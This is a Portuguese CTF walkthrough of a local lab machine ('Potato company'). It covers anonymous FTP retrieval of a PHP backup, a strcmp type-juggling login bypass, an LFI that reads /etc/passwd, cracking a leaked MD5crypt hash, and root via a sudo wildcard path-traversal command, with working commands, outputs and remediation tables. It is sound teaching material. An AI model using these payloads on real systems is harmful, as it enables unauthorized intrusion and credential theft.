---
tags: [pentest, ctf, writeup, "local-lab", "php-webapp"]
alvo: "192.168.159.101"
hostname: "serv"
plataforma: "OffSec-style local lab"
servico: "custom PHP admin panel (Potato company)"
cve: ""
nivel: "Easy"
status: "rooted"
data: "2026-08-20"
atacante_ip: "192.168.45.183"
---

# Walkthrough — Potato company (192.168.159.101)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `hash_webadmin.txt` (hash MD5crypt extraído via LFI e usado no cracking).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Alternativa visual com Burp Suite](#alternativa-visual-com-burp-suite)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → 22 SSH, 80 HTTP, 2112 FTP (ProFTPD, anônimo permitido)
  → FTP anônimo → index.php.bak vazado (credencial hardcoded + estrutura do /admin/)
    → Bypass de login por type juggling (strcmp com array) → cookie revela senha real
      → LFI em dashboard.php?page=log (parâmetro file) → vaza hash de webadmin em /etc/passwd
        → Hash MD5crypt crackeado (rockyou) → SSH como webadmin → local.txt
          → sudo -l: (ALL:ALL) /bin/nice /notes/* → wildcard path traversal → root
```

**Resumo executivo (2-3 linhas):** A máquina ensina como um backup de código-fonte (`.bak`) exposto via FTP anônimo pode vazar tanto credenciais quanto a lógica de autenticação vulnerável. O foothold veio de um bypass de comparação PHP (`strcmp()` com array) seguido de um LFI clássico que vazou um hash de senha do sistema. O privesc explorou uma regra de sudo mal restrita por wildcard (`/notes/*`), contornada com path traversal (`/notes/../../../bin/bash`).

---

## Como pensar neste alvo

- **Observação inicial:** porta 2112 rodando FTP (ProFTPD) permitia login anônimo — incomum e sempre vale testar em qualquer porta não padrão.
- **Restrição:** o site em `http://192.168.159.101/` era estático ("under construction"), sem login visível na raiz — o vetor real estava escondido em `/admin/`.
- **Pergunta ofensiva:** "o backup do FTP (`index.php.bak`) reflete o código realmente em produção, ou é uma versão antiga?" — testado diretamente com curl.
- **Hipótese:** já que o código vazado usava `strcmp()` para comparar senha, e PHP tem uma type-juggling bem conhecida (`strcmp()` retorna `NULL` quando um dos argumentos é array, e `NULL == 0` é `true` em comparação solta), valia tentar `password[]=x`.
- **Teste → resultado:** bypass funcionou de primeira — cookie de sessão retornado continha a senha real do sistema, diferente da hardcoded no backup (indicando rotação de senha desde o backup).
- **Observação 2:** a página `dashboard.php?page=log` tinha um formulário com `file=` — clássico candidato a LFI, testado com `../../../../../../etc/passwd` e confirmado.
- **Observação 3:** `/etc/passwd` continha o hash de `webadmin` diretamente visível (sem shadow separado) — MD5crypt clássico, quebrável com rockyou.
- **Observação 4 (pós-shell):** `sudo -l` mostrou `/bin/nice /notes/*` — padrão de wildcard sudoers já visto em outras máquinas ([[ctf-seppuku-sudo-path-traversal]]), resolvido com traversal.

---

## Conceitos para iniciante total

### PHP type juggling em `strcmp()`

- **O que é:** uma falha de comparação onde a função `strcmp()` do PHP, ao receber um array em vez de string, retorna `NULL` em vez de lançar um erro fatal (em versões antigas do PHP).
- **Por que o bug existe:** o código da aplicação assume que `$_POST['password']` sempre será uma string, mas o PHP permite enviar `password[]=x` via HTTP, transformando o parâmetro num array. `strcmp($array, $string)` retorna `NULL`, e a comparação `$resultado == 0` avalia `NULL == 0` como `true` (comparação "solta", `==`, não `===`).
- **Efeito prático:** o atacante consegue logar sem saber a senha, bastando enviar o campo como array.
- **Analogia:** é como se o segurança de um prédio, ao receber uma "senha" que não é nem número nem palavra (um objeto estranho), simplesmente encolhesse os ombros e deixasse passar, em vez de negar a entrada.

### LFI (Local File Inclusion)

- **O que é:** uma vulnerabilidade onde a aplicação usa um parâmetro controlado pelo usuário para escolher qual arquivo ler/incluir no servidor, sem validar contra saída da pasta esperada.
- **Por que o bug existe:** a aplicação concatena o valor de `file=` direto num caminho de arquivo (ex.: `file_get_contents("/logs/" . $_POST['file'])`), sem checar se o resultado ainda está dentro de `/logs/`.
- **Efeito prático:** o atacante usa `../` (path traversal) para "subir" diretórios e ler qualquer arquivo legível pelo processo do servidor web, como `/etc/passwd`.
- **Analogia:** path traversal é como pedir para andar "3 quarteirões pra trás" numa cidade em vez de seguir só para frente — a aplicação não bloqueia o "para trás", então você sai da área que deveria estar restrita.

### Sudoers wildcard path traversal

- **O que é:** uma regra de `sudo` que permite rodar um binário apenas com argumentos dentro de um diretório específico, usando um wildcard (ex.: `/notes/*`), mas o `sudo` valida isso via `fnmatch()`, que também casa caminhos com `../` desde que comecem literalmente com `/notes/`.
- **Por que o bug existe:** `/notes/../../../bin/bash` começa com a string `/notes/`, então passa no `fnmatch("/notes/*", ...)`, mesmo resolvendo para `/bin/bash` fora do diretório pretendido.
- **Efeito prático:** o atacante executa qualquer binário arbitrário (aqui, `/bin/bash`) como root, através de um comando que deveria estar restrito a um diretório.

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.159.101` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.45.183` |
| Hostname (se houver) | não necessário — acesso direto por IP |
| Ferramentas usadas | `nmap, curl, wget, whatweb, john, sshpass, ssh` |
| Wordlists | `/usr/share/wordlists/rockyou.txt` |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** descobrir a superfície de ataque — quais portas respondem.

**O que fazer:**

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.159.101
```

**Saída obtida:**

```
Nmap scan report for 192.168.159.101
Host is up (0.16s latency).
Not shown: 60844 closed tcp ports (reset), 4688 filtered tcp ports (no-response)
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
2112/tcp open  kip
```

**O que observar:** 22 (SSH), 80 (HTTP) são esperados; 2112 é atípico e nmap nem soube identificar o serviço corretamente (`kip`) — mereceu checagem manual na etapa 2.

**Decisão tomada:** seguir para versão detalhada nas 3 portas encontradas.

### Etapa 2 — Versões e scripts nas portas encontradas

**O que fazer:**

```bash
nmap -p22,80,2112 -sC -sV -oN /tmp/nmap_192.168.159.101.txt 192.168.159.101
```

**Saída obtida:**

```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.1 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Potato company
2112/tcp open  ftp     ProFTPD
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| -rw-r--r--   1 ftp      ftp           901 Aug  2  2020 index.php.bak
|_-rw-r--r--   1 ftp      ftp            54 Aug  2  2020 welcome.msg
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**O que observar:**
- Porta 2112 na verdade é **FTP** (ProFTPD), não "kip" como sugerido na etapa 1 — a detecção de versão (`-sV`) corrigiu isso.
- `ftp-anon` confirma **login anônimo habilitado** — sempre a primeira coisa a testar em qualquer FTP encontrado.
- Um arquivo `index.php.bak` sentado na raiz do FTP é um convite direto a vazamento de código-fonte.

**Decisão tomada:** baixar os arquivos disponíveis via FTP anônimo antes de qualquer outra enumeração — custo baixo, retorno potencialmente alto.

---

## Fase 2 — Enumeração Web/Serviço

**Hipótese/Objetivo:** o backup `index.php.bak` vazado pelo FTP deve conter lógica de autenticação e possivelmente credenciais.

**O que fazer:**

```bash
wget -q ftp://anonymous:anonymous@192.168.159.101:2112/index.php.bak \
        ftp://anonymous:anonymous@192.168.159.101:2112/welcome.msg
cat index.php.bak
```

**Saída obtida:**

```php
<html>
<head></head>
<body>

<?php

$pass= "potato"; //note Change this password regularly

if($_GET['login']==="1"){
  if (strcmp($_POST['username'], "admin") == 0  && strcmp($_POST['password'], $pass) == 0) {
    echo "Welcome! </br> Go to the <a href=\"dashboard.php\">dashboard</a>";
    setcookie('pass', $pass, time() + 365*24*3600);
  }else{
    echo "<p>Bad login/password! </br> Return to the <a href=\"index.php\">login page</a> <p>";
  }
  exit();
}
?>

  <form action="index.php?login=1" method="POST">
                <h1>Login</h1>
                <label><b>User:</b></label>
                <input type="text" name="username" required>
                </br>
                <label><b>Password:</b></label>
                <input type="password" name="password" required>
                </br>
                <input type="submit" id='submit' value='Login' >
  </form>
</body>
</html>
```

**O que observar:**
- Senha hardcoded: `admin:potato`.
- Autenticação feita com `strcmp()` e comparação solta (`==`) — candidato imediato a type-juggling bypass.
- A URL de login usada é `index.php?login=1`, POST com `username`/`password`.

**Checagem manual de onde esse formulário realmente vive no site:**

```bash
for f in dashboard.php admin.php login.php config.php .env backup.zip index.php.bak potato.jpg admin/ dashboard/; do
  CODE=$(curl -so /dev/null -w "%{http_code}" http://192.168.159.101/$f)
  echo "$CODE -> $f"
done
```

**Saída obtida:**

```
404 -> dashboard.php
404 -> admin.php
404 -> login.php
404 -> config.php
404 -> .env
404 -> backup.zip
404 -> index.php.bak
200 -> potato.jpg
200 -> admin/
404 -> dashboard/
```

**O que observar:** a raiz do site (`http://192.168.159.101/`) é uma página estática de fachada ("under construction"); o login real vive em **`/admin/`**, cujo `index.php` bate exatamente com o código vazado pelo backup.

**Decisão tomada:** não foi necessário rodar feroxbuster/gobuster — o backup do FTP já revelou tanto a credencial quanto o caminho real (`/admin/`), e a checagem manual de arquivos confirmou o diretório em segundos.

---

## Fase 3 — Exploração / Foothold

### Tentativa com a credencial vazada

```bash
curl -s -i -c cookies.txt -X POST "http://192.168.159.101/admin/index.php?login=1" \
  -d "username=admin&password=potato"
```

**Saída obtida:**

```
HTTP/1.1 200 OK
<p>Bad user/password! </br> Return to the <a href="index.php">login page</a> <p>
```

**O que observar:** a credencial `admin:potato` do backup **não** funcionava mais no `/admin/` ativo — sinal de que a senha foi rotacionada desde a data do backup (nota do próprio código: *"Change this password regularly"*).

### Bypass de type juggling em `strcmp()`

**Hipótese/Objetivo:** já que o código usa `strcmp($_POST['password'], $pass) == 0`, enviar `password` como array força `strcmp()` a retornar `NULL`, e `NULL == 0` é `true` em PHP (comparação solta).

```bash
curl -s -i -c cookies3.txt -X POST "http://192.168.159.101/admin/index.php?login=1" \
  --data-urlencode "username=admin" --data-urlencode "password[]=x"
```

**Explicação do argumento passado:** `password[]=x` faz o corpo do POST chegar como `$_POST['password'] = ['x']` (array), em vez de string — o parâmetro nunca é comparado normalmente, ele "engana" a checagem de igualdade.

**Saída obtida:**

```
HTTP/1.1 200 OK
Set-Cookie: pass=serdesfsefhijosefjtfgyuhjiosefdfthgyjh; expires=Fri, 20-Aug-2027 14:19:36 GMT; Max-Age=31536000

Welcome! </br> Go to the <a href="dashboard.php">dashboard</a>
```

**O que observar:** o bypass funcionou — e de brinde, o cookie `pass=` retornado revela a **senha real atual do sistema** (`serdesfsefhijosefjtfgyuhjiosefdfthgyjh`), já que o código faz `setcookie('pass', $pass, ...)` com a variável interna, não com o que foi digitado.

**Decisão tomada:** sessão autenticada obtida; seguir para o dashboard.

### Enumeração do dashboard e LFI

```bash
curl -s -b cookies3.txt http://192.168.159.101/admin/dashboard.php
```

**Saída obtida:**

```
<a href="dashboard.php"> Home </a>
<a href="dashboard.php?page=users">Users </a>
<a href="dashboard.php?page=date"> Date </a>
<a href="dashboard.php?page=log"> Logs </a>
<a href="dashboard.php?page=ping"> Ping </a>
```

A página `page=log` expõe um formulário POST com campo `file=` selecionando entre `log_01.txt`, `log_02.txt`, `log_03.txt` — candidato clássico a LFI.

**Confirmar que o vetor existe no alvo:**

```bash
curl -s -b cookies3.txt -X POST "http://192.168.159.101/admin/dashboard.php?page=log" -d "file=log_01.txt"
```

**Saída obtida:**

```
Contenu du fichier log_01.txt :
Operation: password change
Date: January 03, 2020 / 11:25 a.m.
User: admin
Status: OK
```

Confirmado que o parâmetro `file` é lido e o conteúdo refletido — hora de testar traversal.

**Execução do exploit (LFI via path traversal):**

```bash
curl -s -b cookies3.txt -X POST "http://192.168.159.101/admin/dashboard.php?page=log" \
  -d "file=../../../../../../etc/passwd"
```

**Explicação do argumento passado:** o backend provavelmente monta o caminho como `"/algum/dir/logs/" . $_POST['file']`, sem sanitizar `../` — subindo diretórios suficientes chega-se à raiz do filesystem e lê-se `/etc/passwd` diretamente.

**Saída obtida (dado bruto):**

```
Contenu du fichier ../../../../../../etc/passwd :
root:x:0:0:root:/root:/bin/bash
...
florianges:x:1000:1000:florianges:/home/florianges:/bin/bash
...
webadmin:$1$webadmin$3sXBxGUtDGIFAcnNTNhi6/:1001:1001:webadmin,,,:/home/webadmin:/bin/bash
```

**Decisão tomada:** `/etc/passwd` deste sistema guarda o hash de senha do usuário `webadmin` diretamente (formato antigo, sem `/etc/shadow` separado para essa entrada) — hash MD5crypt (`$1$`) pronto para cracking offline.

---

## Fase 4 — Pós-exploração

**Cracking do hash vazado:**

```bash
echo 'webadmin:$1$webadmin$3sXBxGUtDGIFAcnNTNhi6/' > Artefatos/hash_webadmin.txt
john --wordlist=/usr/share/wordlists/rockyou.txt Artefatos/hash_webadmin.txt
john --show Artefatos/hash_webadmin.txt
```

**Saída obtida:**

```
webadmin:dragon
1g 0:00:00:00 DONE
```

**Acesso via SSH:**

```bash
sshpass -p dragon ssh webadmin@192.168.159.101 "id && whoami && hostname"
```

**Saída obtida:**

```
uid=1001(webadmin) gid=1001(webadmin) groups=1001(webadmin)
webadmin
serv
```

**Reconhecimento imediato:**

```bash
ls -la /home/webadmin /home/florianges
```

**Saída obtida:**

```
/home/webadmin:
-rw-r--r-- 1 webadmin webadmin   33 Aug 20 14:16 local.txt
-rw------- 1 webadmin root       32 Sep 28  2020 user.txt
```

**Flag de usuário:**

```bash
cat /home/webadmin/local.txt
```

```
df5bc5334e71d69f4496df8cf144cdb5
```

> `user.txt` foi checado também e continha apenas `"Your flag is in another file..."` — arquivo-isca, conteúdo confirmado antes de descartar (lição: nunca confiar só no nome do arquivo).

---

## Fase 5 — Escalação de Privilégios

**Checklist:**

```bash
sudo -l
find / -perm -4000 -type f 2>/dev/null
cat /etc/crontab
```

**Saída obtida:**

```
User webadmin may run the following commands on serv:
    (ALL : ALL) /bin/nice /notes/*
```

Nenhum SUID incomum nem cron job explorável foi encontrado — o vetor estava no `sudo -l`.

**Vetor de privesc identificado:** regra de sudo restringe `/bin/nice` a argumentos dentro de `/notes/*`, mas essa restrição é feita via wildcard de shell (`fnmatch`), que também casa caminhos contendo `../` desde que a string comece com `/notes/`.

**O que fazer:**

```bash
sudo /bin/nice /notes/../../../bin/bash
```

**Saída obtida:**

```
uid=0(root) gid=0(root) groups=0(root)
root
```

**Flag de root:**

```bash
cat /root/proof.txt
```

```
58aa036405e66aba0dc21a69dc182800
```

> `/root/root.txt` também foi checado e continha apenas `"Your flag is in another file..."` — segundo arquivo-isca da máquina; a flag real estava em `proof.txt`.

---

## Alternativa visual com Burp Suite

**Não executado nesta máquina — alternativa didática.**

**🖥️ Na interface (jeito humano):**
1. Configurar Firefox para proxy `127.0.0.1:8080`
2. Proxy → Intercept → capturar o POST para `admin/index.php?login=1`
3. Enviar para Repeater (Ctrl+R)
4. Mudar o corpo de `password=qualquercoisa` para `password[]=x`
5. Indicador de sucesso: resposta contém `"Welcome!"` e um `Set-Cookie: pass=...`

**🤖 Como eu fiz (equivalente headless):**

```bash
curl -s -i -c cookies3.txt -X POST "http://192.168.159.101/admin/index.php?login=1" \
  --data-urlencode "username=admin" --data-urlencode "password[]=x"
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| Credencial `admin:potato` do backup falhou no `/admin/` real | Senha rotacionada desde o backup de 2020 | Testado bypass de `strcmp()` em vez de insistir na senha |
| `dashboard.php` na raiz do site retornava 404 | Login real não fica em `/`, mas em `/admin/` | Checagem manual de arquivos revelou `/admin/` com 200 |
| Ping da página `?page=ping` não aceitava parâmetro de IP para injeção | Endpoint usa IP fixo (8.8.8.8), sem parâmetro exposto | Abandonado esse vetor, focado em `?page=log` que tinha parâmetro `file` |
| `sudo -l` pedia terminal interativo (`-tt`) | `sudo` exige TTY para ler senha via stdin sem `-S` | Usado `ssh -tt` + `echo senha \| sudo -S` |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| Vazamento de credencial/código via FTP anônimo | Backup `.bak` deixado dentro do diretório raiz do FTP anônimo | Desabilitar login anônimo no ProFTPD; nunca deixar backups de código em diretórios acessíveis |
| Bypass de autenticação (`strcmp()` type juggling) | Comparação solta (`==`) com função que retorna `NULL` para arrays | Usar `hash_equals()` ou `===` combinado com validação de tipo do input |
| LFI em `dashboard.php?page=log` | Parâmetro `file` concatenado direto num caminho de arquivo, sem sanitização | Whitelist explícita dos nomes de arquivo permitidos (`log_01.txt`, etc.), nunca concatenar entrada bruta |
| Hash de senha exposto em `/etc/passwd` | Sistema aparentemente sem `/etc/shadow` protegendo o hash de `webadmin` | Garantir shadow passwords habilitado; hash nunca deveria estar legível por processo web via LFI |
| Privesc via `sudo /bin/nice /notes/*` | Restrição de sudoers por wildcard de caminho, vulnerável a `../` | Usar caminhos absolutos exatos sem wildcard, ou script wrapper que valide o argumento antes de executar |

---

## Glossário

- **Type juggling** — comportamento do PHP (e outras linguagens fracamente tipadas) de converter tipos automaticamente em comparações, criando resultados inesperados como `NULL == 0` sendo `true`.
- **`strcmp()`** — função PHP que compara duas strings; historicamente retorna `NULL` (em vez de erro) quando recebe um array como argumento.
- **LFI (Local File Inclusion)** — inclusão/leitura de arquivo local controlada por entrada do usuário sem validação adequada.
- **Path traversal** — técnica de usar `../` para sair do diretório pretendido e acessar arquivos fora do escopo esperado.
- **MD5crypt (`$1$`)** — formato de hash de senha Unix baseado em MD5 com salt, identificável pelo prefixo `$1$`.
- **Wildcard sudoers bypass** — técnica de contornar uma regra de sudo restrita a um diretório via `*`, usando `../` dentro do próprio argumento para escapar do diretório permitido.
- **CVE** — Common Vulnerabilities and Exposures; identificador público de uma falha conhecida.
- **SUID** — bit que faz um binário executar com as permissões do dono (frequentemente root).
- **RCE** — Remote Code Execution; execução de código arbitrário no alvo.
- **GTFOBins** — catálogo de binários Unix abusáveis para escapar restrições (https://gtfobins.github.io).

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] FTP anônimo checado e explorado
- [x] Credencial do backup testada e descartada (rotacionada)
- [x] Bypass de autenticação identificado e confirmado
- [x] Vetor LFI confirmado no alvo (curl) antes de insistir
- [x] `sudo -l` como primeiro check pós-shell
- [x] `find / -perm -4000` + `/etc/crontab` checados (sem achado, vetor era sudo)
- [x] Flags localizadas por `ls`/`find`, conteúdo lido (arquivos-isca identificados e descartados)
- [x] Artefatos criados salvos em `Artefatos/`
- [x] Todo IP/porta com comando de origem mostrado

---

## Cadeia de exploração resumida

```
nmap portas (22,80,2112) → nmap versões (ProFTPD anon on 2112)
  → FTP anônimo → index.php.bak vazado (credencial + estrutura /admin/)
    → bypass strcmp() type juggling (password[]=x) → cookie revela senha real
      → LFI dashboard.php?page=log (file=../../../../etc/passwd) → hash webadmin
        → john/rockyou → webadmin:dragon → SSH → local.txt
          → sudo -l: /bin/nice /notes/* → /notes/../../../bin/bash → root
```
